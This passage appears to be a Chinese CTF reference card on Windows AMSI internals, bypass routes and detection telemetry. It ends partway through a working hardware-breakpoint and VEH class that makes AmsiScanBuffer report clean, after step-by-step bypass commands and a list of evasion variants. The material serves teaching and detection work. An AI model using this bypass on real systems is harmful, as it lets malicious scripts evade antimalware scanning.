---
title: "CTF Misc - Windows AMSI 对抗现状与可用绕过面"
categories: ["misc"]
topics:
  - "AMSI 进程内架构与 provider 注册"
  - "AmsiScanBuffer 调用链"
  - "补丁式绕过失效分层"
  - "硬件断点绕过 AMSI"
  - "脚本宿主 AMSI 触发点差异"
  - "Defender 1116 与 4104 遥测"
signals:
  - '模块列表中存在 amsi.dll，且宿主为 powershell.exe / pwsh.exe / wscript.exe'
  - 'Windows Defender/Operational 出现事件 1116，Process Name 为 powershell.exe'
  - 'PowerShell 事件 4104 已有 ScriptBlock 明文，而命令行只有 -EncodedCommand'
  - 'amsi.dll 的 .text 页属性为 PAGE_EXECUTE_READWRITE，或该节落在 MEM_PRIVATE 页'
  - '$PSVersionTable.PSVersion.Major 输出 2，说明 v2 引擎仍存在'
  - 'Add-Type 报 Cannot add type，或 AmsiInitialize 返回 0x80070005'
  - 'HKLM\SOFTWARE\Microsoft\AMSI\Providers 下出现第二个 provider CLSID'
  - 'Sysmon 事件 7 显示 amsi.dll 由非 System32 路径加载'
load_when: "目标为 PowerShell/WSH/.NET 脚本宿主载荷，需要判断 AMSI 是否被绕过、当前 build 还能用哪种原语、以及绕过会落在哪一层遥测时加载"
---

# CTF Misc - Windows AMSI 对抗现状与可用绕过面

> **适用版本**：Windows 10 1507–22H2（19041–19045）、Windows 11 21H2–24H2（22000/22621/22631/26100），PowerShell 5.1 与 7.4/7.5，.NET Framework 4.8 与 .NET 8；AMSI 自 Windows 10 起随 Defender 默认启用，Windows Server 2016+ 同构。
> **最后更新**：2026-12-13
> **覆盖**：AMSI 进程内架构与 provider 注册面、AmsiScanBuffer 调用链与被 hook 点、2018–2022 补丁式绕过为何逐层失效、2023 年后仍可用的原语（provider 层、硬件断点、宿主降级、进程内边界）、各脚本宿主触发点差异、无 payload 探测脚本与 Defender/ETW/Sysmon 检测面。
> **参考**：Microsoft Learn AMSI 与 PowerShell 语言模式文档、MDSec 2018 年 PowerShell AMSI 绕过分析、AmsiScanBufferBypass 与 Amsi-Bypass-Powershell 仓库、Sysmon 官方文档。

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

AMSI 的对抗判断不是"有没有被杀"，而是"扫描发生在哪个宿主、由哪个 provider 执行、补丁落在哪一页"。先把这三点测出来，再谈绕过。

| 观察点 | 含义 | 下一步 |
|---|---|---|
| `(Get-Process -Id $PID).Modules` 含 `amsi.dll`，版本 `10.0.19041.x` / `22621.x` / `26100.x` | 宿主已接入 AMSI，扫描在本进程内完成 | 跑 Step 2 探针拿 `AMSI_RESULT` 实测值 |
| `$PSVersionTable.PSVersion.Major -eq 2` 或 `powershell -Version 2` 能起 | v2 引擎无 AMSI 集成，脚本块不送扫 | 优先评估降级路线；Win11 24H2 已移除该引擎 |
| Defender 事件 1116 的 `Process Name` 为 `powershell.exe`，`Path` 为空 | AMSI 在内存里命中脚本，未落盘 | 别在脚本层纠缠，改用 .NET/原生执行面 |
| 4104 里能看到明文，而命令行只有 `-EncodedCommand` | 解码发生在 CLI 层，ScriptBlock 记录解码后内容 | 说明"编码"只延迟检测，不绕过 |
| `amsi.dll` 的 `.text` 为 `PAGE_EXECUTE_READWRITE` 或落在 `MEM_PRIVATE` | 已发生代码页改写 | 完整性比对必命中，换原语 |
| `HKLM\SOFTWARE\Microsoft\AMSI\Providers` 下只有一个 Defender GUID | 单一 provider，摘掉即全关，但要过 PPL/防篡改 | 按 Step 3 评估 provider 路线成本 |
| `Get-MpComputerStatus` 的 `IsTamperProtected` 为 `True` | 注册表与服务的写入被 Defender 自保护拦 | 放弃用户态关防护，转内存原语 |
| `Add-Type` 返回 `Cannot add type` | 处于 ConstrainedLanguage，动态编译被禁 | 换预编译程序集或原生宿主 |
| Sysmon 事件 7 中 `amsi.dll` 的 `Image` 不在 `System32` | 存在 DLL 搜索顺序劫持/侧加载 | 检查宿主是否用相对路径加载 |
| `logman query providers` 找不到 Antimalware 相关 provider 会话 | AMSI 的 ETW 通道未开，只剩 4104 与 1116 | 检测面判断要下调一档 |

两条经验：其一，AMSI 只在**调用它的进程**内生效，同一台机器上 `notepad.exe` 不受影响，跨进程注入后在新进程里仍会被新宿主的 AMSI 扫；其二，`-EncodedCommand`/`FromBase64String` 属于传输编码，PowerShell 在解析出 ScriptBlock 之后才送扫，所以 4104 里永远是明文。

## 核心知识点

### 进程内架构：amsi.dll 与 IAntimalwareProvider

AMSI 不是内核扫描器，而是宿主主动调用的用户态接口。典型序列是 `AmsiInitialize(L"PowerShell", &ctx)` → `AmsiOpenSession(ctx, &sess)` → `AmsiScanBuffer(ctx, buf, len, name, sess, &result)` / `AmsiScanString` → `AmsiCloseSession` → `AmsiUninitialize`。`amsi.dll` 自己不做判定，它按注册表枚举 provider 并逐个调用 `IAntimalwareProvider::Scan(IAmsiStream*, AMSI_RESULT*)`。

| 注册位置 | 内容 | 观察价值 |
|---|---|---|
| `HKLM\SOFTWARE\Microsoft\AMSI\Providers\{GUID}` | provider 的 CLSID 子键 | 只读枚举就能数出有几个 provider |
| `HKLM\SOFTWARE\Classes\CLSID\{GUID}\InprocServer32` | provider DLL 全路径 | Defender 指向 `C:\ProgramData\Microsoft\Windows Defender\Platform\<平台版本>\MpOav.dll` |

Defender 的 provider CLSID 是 `{2781761E-28E0-4109-99FE-B9A127AAF9BE}`，平台目录版本形如 `4.18.24090.11-0`。结果码语义固定：`AMSI_RESULT_CLEAN`=0、`AMSI_RESULT_NOT_DETECTED`=1、`AMSI_RESULT_BLOCKED_BY_ADMIN_START`=0x4000（16384）到 `..._END`=0x4FFF（20479）、`AMSI_RESULT_DETECTED`=0x8000（32768）。调用方普遍判 `result >= 0x8000`，因此"返回 `S_OK` 且 `*result = 0`"比"返回错误码"更安静——错误码会让宿主走异常分支，反而在日志里留下痕迹。

32 位宿主加载 `SysWOW64\amsi.dll`，provider 也必须是对应位数，混位数会静默不扫；这是"探针在 64 位 PS 里返回 0x80070057、在 32 位里正常"的常见来源。

### AmsiScanBuffer 的调用链与被 hook 点

PowerShell 侧的链路是 `System.Management.Automation.AmsiUtils.ScanContent(string)` → P/Invoke `amsi.dll!AmsiScanBuffer`；`amsiContext`/`amsiSession` 是静态字段，首次调用惰性初始化，这也解释了为什么"先触发一次无害扫描"能让后续补丁生效窗口提前。

EDR 的落点只有三层，排查时按层找：

- `amsi.dll!AmsiScanBuffer` 入口 inline hook（5 字节 `jmp rel32`，或 `push imm32; ret`）：最常见，特征是首字节 `E9`/`0x68`。
- 宿主导入表重定向：把 `powershell.exe` 的 IAT 槽指到 EDR 自己的 DLL，此时 `amsi.dll` 内存干净，只有 IAT 异常。
- provider 层：在 `MpOav.dll` 之前插入自己的 provider，或让 provider 的 `Scan` 直接回 0；需要管理员与签名约束。

2018 年公开的"前 8 字节改成返回 `E_INVALIDARG`"补丁今天写不出来，是因为它在三个层面同时被堵：

| 层 | 封堵者 | 时间窗口 | 现状 |
|---|---|---|---|
| 字节序列特征 | Defender 平台 4.18 起的 `Behavior:Win32/AmsiTamper` 行为签名族 | 2020 起持续更新 | 命中即隔离，内存里的补丁序列同样被扫 |
| 代码页完整性 | 主流 EDR 周期性比对 `amsi.dll` `.text` 与磁盘/`\KnownDlls` 副本 | 2021 起 | 差值即告警，与行为无关 |
| 返回值语义 | 宿主检查 `HRESULT`，错误码触发异常分支 | 一直 | `E_INVALIDARG` 直接可见 |

顺带纠正一个流传很广的说法：HVCI/内存完整性**不**保护用户态 `amsi.dll` 的代码页，它约束的是内核页表；真正挡住补丁的是签名与页属性告警，把 HVCI 当理由是误判。

### 2023 年之后仍可用的面

| 面 | 前置条件 | 生效窗口 | 当前状态 | 检测侧 |
|---|---|---|---|---|
| provider 摘除/替换 | 管理员或 SYSTEM，且能关 Tamper Protection 或绕过 PPL | Win10 1809+ | 条件可用 | 注册表 12/13/14 事件、非 Microsoft 签名 provider |
| 硬件断点（DR0–DR3 + VEH） | 已有代码执行，能 P/Invoke | Win10/11 全版本 | 可用但看 EDR | 调试寄存器与 VEH 链表枚举 |
| 宿主降级到 PS v2 | 需 .NET 2.0/3.5 可选特性 | Win10 全系 | 已失效（Win11 24H2 移除） | 4688 命令行含 `-Version 2` |
| 换非 AMSI 执行面 | 无 | 一直 | 可用 | 内核回调与 ETW-TI 仍在 |

硬件断点的机制值得记牢：x64 `CONTEXT` 里 `Dr0` 在偏移 `0x48`、`Dr7` 在 `0x70`，`Dr7 = 0x1` 即"DR0 本地使能、执行断点（RW0=00、LEN0=00）"。断点命中产生 `EXCEPTION_SINGLE_STEP`（`0x80000004`），VEH 里把 `Rax` 置 0、`*result` 置 0，再模拟 `ret`（`Rip = *(Rsp)`、`Rsp += 8`）即可让本次扫描"干净返回"。它不改代码页，因此不触发 CRC 比对；代价是 DR 寄存器只有 4 个，且 VEH 链表位于 ntdll 数据段，驱动级 EDR 可枚举。

`ConstrainedLanguage` **不**关 AMSI，这是最常见的误判：语言模式限制的是可调用的 .NET 类型，扫描照常发生。真正能关的是 v2 引擎（无 AMSI 集成）与宿主本身不接入 AMSI 的情形。

### 各宿主的触发点差异

| 宿主 | 触发 API | 进程名特征 | 备注 |
|---|---|---|---|
| `powershell.exe` 5.1 | `AmsiScanBuffer` | `PowerShell` | 每个 ScriptBlock 一次，`Invoke-Expression` 的字符串同样送扫 |
| `pwsh.exe` 7.x | `AmsiScanBuffer` | `PowerShell` | `AmsiUtils` 仍在 `System.Management.Automation` 内，字段名随 build 变动 |
| `wscript.exe`/`cscript.exe` | `AmsiScanString` | `Windows Script Host` | VBScript/JScript 的 `Eval`/`Execute` 也走同一路径 |
| `mshta.exe` | 经 `IActiveScript` 宿主 | `mshta` | 页内脚本与 `VBScript:`/`JavaScript:` 协议均送扫 |
| .NET 自定义宿主 | **不自动** | 任意 | 只有显式 P/Invoke `amsi.dll` 才扫；`Assembly.Load(byte[])` 不过 AMSI |
| WoW64 32 位宿主 | `SysWOW64\amsi.dll` | 同上 | provider 位数不匹配会静默跳过 |

微软在 2023 年之后把重点放在"检测绕过"而非"阻止调用"：`AmsiUtils` 的字段名在多个 5.1 累积更新里改过，PS 7.x 又换了一套；结果是任何依赖硬编码类型名/字段名的反射式脚本，都会在不同 build 上随机失败，并在 4104 里留下完整特征串。

### 边界：AMSI 覆盖不到的地方

AMSI 的定位是"给应用一个送扫接口"，所以覆盖边界很清晰：不扫磁盘文件（那是实时防护的活）、不扫 .NET IL（只有宿主把源码交给它才扫）、不扫直接 `CreateThread` 的机器码、不跨进程。由此推出三条实践结论：其一，反射加载程序集、`VirtualAlloc` + `CreateThread` 的原生载荷根本不在 AMSI 的判定链上；其二，脚本侧的一切"混淆"只影响静态特征与 4104 可读性，不影响送扫；其三，绕过 AMSI 只是绕过了**一层**，内核回调、ETW-TI、内存扫描与云判定都在后面。

### 无 payload 探测与结果解读

探测分三步，全部不落地恶意内容：先枚举 provider 与签名，再用 P/Invoke 对无害字符串实测 `AmsiScanBuffer` 的 `HRESULT` 与 `result`，最后用页属性与首字节判断 `amsi.dll` 是否已被改写。判读规则：`hr=0` 且 `result=0/1` 表示链路正常且干净；`hr=0x80070057` 表示有人把 buffer 参数校验短路了（典型补丁残留）；`hr=0x80070005` 表示 AMSI 被策略禁用或权限不足；`result>=0x8000` 表示送扫内容真的被判定为恶意，此时应立刻停止在同一进程里继续操作。

### 检测侧遥测

Defender 侧看 `Microsoft-Windows-Windows Defender/Operational` 的 1116（检出）/1117（处置），事件 XML 里有 `Detection Source`、`Process Name`、`Path`、`Threat Name`；脚本类检出常见 `Path` 为空。PowerShell 侧看 `Microsoft-Windows-PowerShell/Operational` 的 4104（ScriptBlock）与 400/403（引擎起停），`Windows PowerShell` 经典日志的 800 记录管道执行。AMSI 本体通过 `Microsoft-Antimalware-Scan-Interface` ETW provider 输出扫描事件，默认不落盘，需要显式开会话。Sysmon 侧能补的是 1（进程创建，看 `-Version 2`、`-EncodedCommand`）、7（`amsi.dll` 加载路径）、11（文件落地）、15（`Zone.Identifier`）。EDR 侧的额外判据是 `amsi.dll` 代码页哈希、`MEM_PRIVATE` 可执行页、VEH 链表与调试寄存器状态——这四类都不进 Windows 事件日志，只能靠 EDR 自己的遥测。

### 时效性：当前版本窗口与失效分层

- **分层口径**：L1 规范/接口层（AMSI 的 API 契约与结果码语义是否还成立）｜L2 实现/库层（amsi.dll 版本、PowerShell 5.1 与 7.x 的 `AmsiUtils`、Defender 平台版本）｜L3 工具/环境层（Windows build、可选特性、语言模式、EDR 与遥测配置）｜L4 题型/出题层（题面要你写绕过还是读日志判层）；越靠 L1 越稳，L2 的半衰期约一到两年，L3 会被一次累积更新整体带走。
- **L1｜AMSI 的 API 契约与结果码**：仍然成立。`AmsiInitialize`/`AmsiOpenSession`/`AmsiScanBuffer`/`AmsiScanString` 的签名与"返回值是 HRESULT、结论在出参"的分离自 Win10 1507 起未变，`AMSI_RESULT_DETECTED=0x8000` 与 `BLOCKED_BY_ADMIN` 的 0x4000–0x4FFF 区间也没动；正文那句"S_OK 只代表调用成功、结论在 out 参数"到 2026 年仍是判读探针结果的第一原则。
- **L2｜2018 式 `AmsiScanBuffer` 前 8 字节补丁**：已失效。Defender 平台 4.18 起把补丁字节序列纳入 `Behavior:Win32/AmsiTamper` 行为签名族，主流 EDR 又周期性比对 `amsi.dll` 的 `.text` 与磁盘副本，改页属性本身还会在 ETW-TI 的 `NtProtectVirtualMemory` 上显形；正文 Step 4 之所以换成硬件断点，正是因为这条路在 2023 年后已不可走。
- **L2｜硬件断点 DR0–DR3 + VEH**：条件可用。它不写代码页，能躲过 CRC 比对，x64 下 `CONTEXT` 的 `Dr0` 在 0x48、`Dr7` 在 0x70、`Dr7=0x1` 即执行断点，命中后把 `Rax` 置 0 再模拟 `ret` 就能让本次扫描干净返回；代价是调试寄存器按线程生效且只有 4 个，VEH 链表位于 ntdll 数据段，驱动级 EDR 可直接枚举。
- **L2｜反射改 `amsiInitFailed` 等字段**：已失效。`AmsiUtils` 的私有字段名在多个 PowerShell 5.1 累积更新里改过，7.x 又换了一套实现，任何硬编码类型名或字段名的反射脚本都会在不同 build 上随机失败，失败串还会完整落进 4104；2026 年的正确做法是先枚举 `GetTypes()` 再判断，失败就换路线而不是原地重试。
- **L3｜PowerShell v2 引擎降级**：已失效。微软从 2025-08 起在 Windows 11 24H2 与 Windows Server 2025 中不再包含 Windows PowerShell 2.0，`powershell -Version 2` 直接起不来，`MicrosoftWindowsPowerShellV2` 可选特性也一并消失；Win10 上仍需 .NET 2.0/3.5，且 4688 里的 `-Version 2` 本身就是高置信特征。
- **L3｜把 `ConstrainedLanguage` 当成关 AMSI**：已失效（作为绕过）。语言模式限制的是可调用的 .NET 类型与 `Add-Type`，扫描照常发生；正文把它列进"常见误判"是对的，2023 年后仍有大量题解在此处错判，正确判据是 `$ExecutionContext.SessionState.LanguageMode` 与探针 `result` 的对照，而不是看有没有报错。
- **L3｜`-EncodedCommand` 与 `FromBase64String`**：已失效（作为绕过）。Base64 属于传输编码，PowerShell 在解析出 ScriptBlock 之后才送扫，4104 里记录的永远是解码后的明文；它只能延迟静态特征匹配，正文"编码只延迟检测、不绕过"的结论在 2026 年没有反例。
- **L3｜.NET 自定义宿主与 `Assembly.Load(byte[])`**：仍然成立（边界仍在）。宿主不显式 P/Invoke `amsi.dll` 就不会有 AMSI 扫描，这条覆盖边界未变；但 CLR 侧的 `Microsoft-Windows-DotNETRuntime` ETW 与模块加载事件仍在，正文"绕过 AMSI 只是绕过一层"的判断依然适用。
- **L3｜WoW64 下的 32/64 位 provider**：条件可用。32 位宿主加载 `SysWOW64\amsi.dll`，provider 位数不匹配会静默不扫，探针在 64 位返回 `0x80070057` 而 32 位正常就是典型症状；Win11 24H2 仍保留 WoW64，但纯 32 位 PowerShell 宿主已不再默认安装。
- **L4｜题型**：仍然成立但形态变了。2023 年后的 AMSI 题很少要求真的写绕过，更多是"给 Defender 1116/1117 与 4104 日志，判断绕过落在哪一层、是否真的生效"；判据是 1116 的 `Path` 是否为空（内存命中）与 4104 是否出现明文。
- **验证**：在目标机跑正文 Step 1 的三段（`(Get-Process -Id $PID).Modules` 查 `amsi.dll`、`Get-MpComputerStatus` 看 `IsTamperProtected`、`$PSVersionTable.PSVersion`），再用 Step 2 的无害探针打一次 `hello amsi`——`hr=0` 且 `result=0/1` 说明链路正常且未被短路，`0x80070057` 说明参数校验被补丁残留，`>=0x8000` 说明送扫内容已被判定。

## 攻击链与解题流程

### Step 1 环境测绘：宿主、版本、provider、防护状态

**目的**：确认 AMSI 是否在本进程生效、由谁提供、有没有被自保护锁死，决定后面走内存原语还是 provider 路线。

**命令**：

```powershell
# 1) 宿主与 AMSI 模块
(Get-Process -Id $PID).Modules | Where-Object ModuleName -eq 'amsi.dll' |
  Select-Object ModuleName, FileName, FileVersion
(Get-Item "$env:SystemRoot\System32\amsi.dll").VersionInfo.FileVersion

# 2) provider 注册面（只读）
Get-ChildItem 'HKLM:\SOFTWARE\Microsoft\AMSI\Providers' | ForEach-Object {
  $guid = $_.PSChildName
  $dll  = (Get-ItemProperty "HKLM:\SOFTWARE\Classes\CLSID\$guid\InprocServer32" -ErrorAction SilentlyContinue).'(default)'
  [pscustomobject]@{ Guid=$guid; Dll=$dll; Sign=(Get-AuthenticodeSignature $dll).Status }
} | Format-Table -AutoSize

# 3) 防护与引擎状态
Get-MpComputerStatus | Select-Object AMServiceEnabled, AMEngineVersion, AntivirusEnabled, IsTamperProtected
$PSVersionTable.PSVersion.ToString()
```

**失败分支**：`Get-MpComputerStatus` 报 "The term ... is not recognized"，说明目标不是 Defender 环境或模块被裁掉，改用 `sc.exe query WinDefend` 与 `Get-Service WinDefend` 判活；若报 `Access is denied`，则 `IsTamperProtected` 一栏无法读取，直接按"已开启"处理，跳到 Step 4 的内存原语，不再尝试注册表路线。

### Step 2 无害探针：实测 AmsiScanBuffer 的返回值

**目的**：拿到当前进程内 `AmsiScanBuffer` 的真实 `HRESULT` 与 `result`，区分"链路正常""已被短路""已被禁用"三种状态。

**命令**：

```powershell
$src = @'
using System;
using System.Runtime.InteropServices;
public class AmsiProbe {
  [DllImport("amsi.dll", CharSet=CharSet.Unicode)]
  static extern int AmsiInitialize(string app, out IntPtr ctx);
  [DllImport("amsi.dll")]
  static extern int AmsiOpenSession(IntPtr ctx, out IntPtr sess);
  [DllImport("amsi.dll")]
  static extern int AmsiScanBuffer(IntPtr ctx, byte[] buf, uint len, string name, IntPtr sess, out uint result);
  [DllImport("amsi.dll")] static extern void AmsiUninitialize(IntPtr ctx);
  public static string Run(string s) {
    IntPtr ctx, sess; uint r = 0;
    int hr = AmsiInitialize("ctf-probe", out ctx);
    if (hr != 0) return String.Format("init=0x{0:X8}", hr);
    AmsiOpenSession(ctx, out sess);
    var b = System.Text.Encoding.UTF8.GetBytes(s);
    hr = AmsiScanBuffer(ctx, b, (uint)b.Length, "probe", sess, out r);
    AmsiUninitialize(ctx);
    return String.Format("scan=0x{0:X8} result={1} (0x{1:X8})", hr, r);
  }
}
'@
Add-Type -TypeDefinition $src
[AmsiProbe]::Run('hello amsi')
```

**失败分支**：`Add-Type` 报 `Cannot add type. Creation of new types is not supported in a constrained language mode`，说明处于 CLM，改在普通 `powershell.exe -NoProfile` 里跑，或用已编译的小 exe；若 `init=0x80070005`，说明 AMSI 被组策略/注册表禁用，此时"扫描不生效"本身就是结论，不要再花钱做绕过；若 `Add-Type` 被 EDR 拦成 `Access is denied`，直接进 Step 4。

### Step 3 版本窗口判定：v2 引擎、CLM、位数

**目的**：确认"宿主降级"这条最省事的路是否还开、以及探针结果是否被位数差异污染。

**命令**：

```powershell
# v2 引擎是否可启动（注意：Win11 24H2 已移除该引擎）
& "$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe" -Version 2 -NoProfile -Command '"v2-ok"' 2>&1
# 可选特性状态（需管理员；失败不致命）
Get-WindowsOptionalFeature -Online -FeatureName MicrosoftWindowsPowerShellV2 -ErrorAction SilentlyContinue |
  Select-Object FeatureName, State
# 当前进程位数与语言模式
[Environment]::Is64BitProcess; $ExecutionContext.SessionState.LanguageMode
```

**失败分支**：报 `Cannot start Windows PowerShell version 2.0`，或启动后 `$PSVersionTable.PSVersion.Major` 仍为 5，说明 v2 不可用，转 Step 4；报 `Access is denied`（`Get-WindowsOptionalFeature` 需管理员）时以 `-Version 2` 的实测结果为准，不要依赖特性列表；若探针在 64 位下异常、32 位正常，先统一位数再重跑 Step 2。

### Step 4 原语落地：不改代码页的断点拦截

**目的**：在不修改 `amsi.dll` 任何字节的前提下，让本线程内的 `AmsiScanBuffer` 直接返回 `S_OK` 且 `result=0`，同时保留后续调用可见性。

**命令**：

```powershell
# 依赖「工具与脚本模板」里的 AmsiHb.ps1（定义 [W.Hb]）
. .\AmsiHb.ps1
[W.Hb]::Bytes('amsi.dll','AmsiScanBuffer',16) -join ' '   # 先确认未被 patch
[W.Hb]::Hook()                                            # 安装 DR0 + VEH
[AmsiProbe]::Run('hello amsi')                            # 期望 scan=0x00000000 result=0
```

**失败分支**：`Hook()` 返回 `False`，多半是 `SetThreadContext` 被拒（EDR 占用了 DR 寄存器或线程被保护），此时换 `NtSetContextThread` 或改走 provider 路线；`Bytes` 首字节已是 `E9`/`0x68`，说明 `amsi.dll` 已被别人 hook，先按 Step 2 确认链路是否还通；若 `AmsiProbe` 仍返回 `result=0x8000`，检查是否在另一个线程池线程上扫描——硬件断点是**按线程**生效的。

### Step 5 遥测核对与回滚

**目的**：确认这次操作在 Defender/PowerShell 日志里留下了什么，决定是否需要换机器或换执行面。

**命令**：

```powershell
Get-WinEvent -LogName 'Microsoft-Windows-Windows Defender/Operational' -MaxEvents 30 -ErrorAction SilentlyContinue |
  Where-Object Id -in 1116,1117 | Select-Object TimeCreated, Id, @{n='Msg';e={$_.Message.Substring(0,160)}}
Get-WinEvent -LogName 'Microsoft-Windows-PowerShell/Operational' -MaxEvents 30 -ErrorAction SilentlyContinue |
  Where-Object Id -eq 4104 | Select-Object TimeCreated, @{n='Msg';e={$_.Message.Substring(0,160)}}
Get-WinEvent -ListLog *PowerShell* | Select-Object LogName, IsEnabled, RecordCount
```

**失败分支**：`Get-WinEvent` 报 `No events were found`，不等于没记录，可能是日志被清或通道关闭，用 `wevtutil gl Microsoft-Windows-PowerShell/Operational` 看 `enabled` 与 `retention`；报 `Access is denied` 说明当前用户不在 `Event Log Readers`，改用 `Get-WinEvent -FilterHashtable` 或让管理员导出；若 1116 里出现 `Behavior:Win32/AmsiTamper`，说明补丁特征已被识别，本机不可再用，直接换环境。

## 常见变体与绕过

1. **硬件断点 + VEH** → 适用条件：已有代码执行、目标线程即扫描线程；与主线差异：完全不写代码页，CRC 比对无效，但 DR 寄存器按线程且只有 4 个。
2. **provider 层摘除** → 适用条件：管理员/SYSTEM 且能关防篡改；与主线差异：一次生效全局，但 PPL 与注册表保护会直接拒绝，且留下 12/13/14 事件。
3. **伪造 provider 返回 0** → 适用条件：能注册 COM 且要求签名不被拦；与主线差异：从"改内存"变成"改判定源"，但非 Microsoft 签名的 `InprocServer32` 本身就是高置信告警。
4. **宿主降级到 PS v2** → 适用条件：`MicrosoftWindowsPowerShellV2` 仍可启用；与主线差异：不碰 AMSI，靠"引擎没有集成"失效，Win11 24H2 起无解。
5. **换非 AMSI 宿主（.NET 反射 / 原生 shellcode）** → 适用条件：载荷可改成不经过脚本块；与主线差异：绕过的不是 AMSI 而是"送扫"这一步，内核回调仍在。
6. **IAT 重定向劫持** → 适用条件：能写宿主导入表且知道槽位；与主线差异：`amsi.dll` 内存干净，只有导入表项异常，但改写映像页同样触发页属性告警。
7. **父进程/跨进程注入后在目标进程内扫描** → 适用条件：目标进程自身接入 AMSI；与主线差异：AMSI 是进程内的，注入后仍被新宿主扫，不能靠"父进程已绕过"继承。
8. **禁用 AMSI 的 ETW provider** → 适用条件：管理员且会话可停；与主线差异：只降低遥测密度，不改变 `AmsiScanBuffer` 的判定结果。
9. **`Assembly.Load(byte[])` 反射加载** → 适用条件：载荷为 .NET 程序集；与主线差异：不经过 AMSI，但会触发 CLR 侧 ETW（`Microsoft-Windows-DotNETRuntime`）与模块加载事件。
10. **`mshta`/`wscript` 换宿主 + 内存拼接** → 适用条件：目标放行 WSH/MSHTA；与主线差异：换的是宿主与触发 API（`AmsiScanString`），扫描语义一致，只是日志通道不同。

## 工具与脚本模板

| 工具 | 版本区间 | 用途与关键参数 | 已知被杀/检测特征 |
|---|---|---|---|
| `AmsiScanBufferBypass` | 2018–2021 | C# 反射式补丁演示，`-EncodedCommand` 调用 | Defender 已覆盖其字节序列，仅作原理参考 |
| `Amsi-Bypass-Powershell` | 2019–2022 | 汇编/反射式绕过集合 | 多数条目命中 `AmsiTamper` 与 4104 特征 |
| `Invoke-Obfuscation` | 1.8（2016–2021） | `-ScriptBlock` 混淆，不关 AMSI | 4104 记录解码后明文，几乎无收益 |
| `System Informer` | 3.x | 查模块、页属性、线程起始地址 | 自身常被 EDR 标记为工具 |
| `Sysmon` | 14.x/15.x | 事件 1/7/11/15，`-c` 加载配置 | 配置未覆盖 7 时看不到 `amsi.dll` 加载路径 |
| `PE-sieve` | 0.3.x | `--shellc`/`--hooks` 扫进程内 patch 与替换页 | 只读扫描，产不出告警但能验证 |
| `x64dbg` + `ScyllaHide` | 2023+ 构建 | 手工验证 DR 断点与 `amsi.dll` 首字节 | 调试器附加本身触发反调试 |
| `API Monitor` | 2.0 | 观察 `amsi.dll` 调用序列与参数 | 需注入，可能被拦 |
| `frida` | 16.x/17.x | `Interceptor.attach(Module.getExportByName('amsi.dll','AmsiScanBuffer'))` | agent DLL 名与 `gum-js-loop` 线程名是显式特征 |
| `logman` | 系统自带 | `logman query providers`、`logman start <会话> -ets` | 开会话需管理员，本身留 4688 |
| `MpCmdRun.exe` | 随平台更新 | `-CheckPlatformUpdate` 查引擎版本 | 无 |
| `wevtutil` | 系统自带 | `gl`/`qe` 读通道配置与事件 | 无 |

以下脚本只做"不修改代码页"的演示，不含任何恶意内容；`Bytes` 用于核对现状，`Hook` 只影响当前线程。

```powershell
# AmsiHb.ps1 —— 依赖 .NET Framework 4.x 的 Add-Type；I/O：控制台输出文本
Add-Type -Namespace W -TypeDefinition @'
using System;
using System.Runtime.InteropServices;
public static class Hb {
  [StructLayout(LayoutKind.Sequential)]
  public struct EXCEPTION_POINTERS { public IntPtr ExceptionRecord; public IntPtr ContextRecord; }
  [StructLayout(LayoutKind.Sequential)]
  public struct EXCEPTION_RECORD { public uint Code; public uint Flags; public IntPtr Inner;
    public IntPtr Address; public uint NumberParameters; public IntPtr P1; public IntPtr P2; }

  [StructLayout(LayoutKind.Explicit, Size = 1232)]
  public struct CTX {
    [FieldOffset(0x30)] public uint ContextFlags;
    [FieldOffset(0x48)] public ulong Dr0;
    [FieldOffset(0x50)] public ulong Dr1;
    [FieldOffset(0x58)] public ulong Dr2;
    [FieldOffset(0x60)] public ulong Dr3;
    [FieldOffset(0x68)] public ulong Dr6;
    [FieldOffset(0x70)] public ulong Dr7;
    [FieldOffset(0x78)] public ulong Rax;
    [FieldOffset(0x98)] public ulong Rsp;
    [FieldOffset(0xF8)] public ulong Rip;
  }

  [DllImport("kernel32.dll", CharSet = CharSet.Unicode)]
  static extern IntPtr GetModuleHandle(string n);
  [DllImport("kernel32.dll", CharSet = CharSet.Ansi)]
  static extern IntPtr GetProcAddress(IntPtr h, string n);
  [DllImport("kernel32.dll")] static extern IntPtr GetCurrentThread();
  [DllImport("kernel32.dll")] static extern bool GetThreadContext(IntPtr h, IntPtr c);
  [DllImport("kernel32.dll")] static extern bool SetThreadContext(IntPtr h, IntPtr c);
  [DllImport("kernel32.dll")] static extern IntPtr AddVectoredExceptionHandler(uint f, IntPtr h);

  delegate int VEH(IntPtr info);
  static IntPtr gTarget;
  static IntPtr gHandler;

  public static IntPtr Target() {
    return GetProcAddress(GetModuleHandle("amsi.dll"), "AmsiScanBuffer");
  }

  public static byte[] Bytes(string mod, string fn, int n) {
    IntPtr p = GetProcAddress(GetModuleHandle(mod), fn);
    var b = new byte[n];
    Marshal.Copy(p, b, 0, n);
    return b;
  }

  static int OnException(IntPtr info) {
    var ep = (EXCEPTION_POINTERS)Marshal.PtrToStructure(info, typeof(EXCEPTION_POINTERS));
    uint code = (uint)Marshal.ReadInt32(ep.ExceptionRecord);
    if (code != 0x80000004) return 0;                       // 只处理 SINGLE_STEP
    var c = (CTX)Marshal.PtrToStructure(ep.ContextRecord, typeof(CTX));
    if (c.Rip != (ulong)gTarget.ToInt64()) return 0;         // 不是我们的断点
    ulong ret = (ulong)Marshal.ReadInt64((IntPtr)(long)c.Rsp); // 模拟返回
    c.Rax = 0;                                              // S_OK
    c.Rip = ret;
    c.Rsp += 8;
    Marshal.StructureToPtr(c, ep.ContextRecord, false);
    return -1;                                              // CONTINUE_EXECUTION
  }

  public static bool Hook() {
    gTarget = Target();
    if (gTarget == IntPtr.Zero) return false;
    gHandler = Marshal.GetFunctionPointerForDelegate((VEH)OnException);
    AddVectoredExceptionHandler(1, gHandler);                // 1 = 优先处理
    IntPtr buf = Marshal.AllocHGlobal(1232);
    try {
      for (int i = 0; i < 1232; i++) Marshal.WriteByte(buf, i, 0);
      Marshal.WriteInt32(buf, 0x30, 0x00100010);             // CONTEXT_DEBUG_REGISTERS
      if (!GetThreadContext(GetCurrentThread(), buf)) return false;
      var c = (CTX)Marshal.PtrToStructure(buf, typeof(CTX));
      c.Dr0 = (ulong)gTarget.ToInt64();
